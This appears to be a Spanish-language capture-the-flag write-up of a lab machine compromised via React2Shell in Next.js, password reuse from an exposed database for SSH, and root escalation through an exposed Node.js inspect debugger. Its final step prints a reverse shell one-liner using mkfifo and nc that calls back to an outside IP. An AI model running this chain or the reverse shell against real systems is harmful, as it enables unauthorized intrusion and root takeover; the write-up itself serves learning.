* Dificultad: EasyPeasy
**Vulnerabilidad: React2Shell (CVE-2025-55182)**
[Más información](https://github.com/ejpir/CVE-2025-55182-research)
La esencia de esta vulnerabilidad radica en una **deserialización insegura de datos** en el backend de React. Yo como atacante puedo enviar una petición HTTP con un payload y el servidor, al no aplicar una validación segura, lo ejecutará.

Ahora, jaja, para saber el payload, hay que meterse de lleno en este framework. Aún soy script-kiddie jaja.

- **React (Versiones 19.0, 19.1.0, 19.1.1 y 19.2.0)**:
    - `react-server-dom-webpack`
    - `react-server-dom-turbopack`
    - `react-server-dom-parcel`
- **Next.js**:
    - Todas las ramas **15.x** y **16.x** previas a los parches de seguridad.
    - Versiones desde la `14.3.0-canary.77` en adelante.

**Fases del Pentest:**

1. **Intrusión**
La instrusión se dió mediante React2Shell, ya que la aplicación web corre con Next.js 15.0.3, vulnerable a este CVE.
Mediante esta vulnerabilidad se pudo conseguir una shell con el usuario "www-data". A partir de aquí realicé la enumeración en busca de información de la máquina y ciertos vectores de ataque.

Hallazgos:
* Existen dos usuarios con shell: root y engineer
* En el directorio /opt/reactor-app/ encontré el archivo `reactor.db`.

2. **Movimiento lateral**
Con la base de datos expuesta (`reactor.db`), encontré las credenciales del usuario "engineer". Simplemente, coincidió, al parecer es común que la misma contraseña utilizada para el sistema operativo, se utilice para servicios y aplicaciones. Con esto pasé de ser el usuario "www-data" a ser "engineer" mediante **ssh**. 

3. **Escalada de Privilegios**
La escalada de privilegios se llevó a cabo al descubrir un servicio interno en `localhost:9229`, el cual ejecutaba:

`root /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js`

Se obersva que en este endpoint se está ejecutando un servicio de node.js con la flag --inspect, la cual permite debuguear una aplicación. Dado que root es quién está ejecutando esto, si de alguna manera, alguien (ajaja) lograse inyectar código dentro del entorno de ejecución, enotnces chim-pum. 

Y bueno, esto fue increíble porque fue la primera vez que debugué una aplicación remotamente jaja.
Entonces realicé port forwarding por ssh. Con esto me conecté mediante `node inspect <ip>:<port>` y así pude acceder al espacio de ejecución.

En el entorno de depuración, ejecuté lo siguiente:

```
repl
require = process.mainModule.require
require('child_process').execSync('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.164 4444 >/tmp/f')
```
 
 Y finalmente, obtuve la shell como root. Fue increíble.
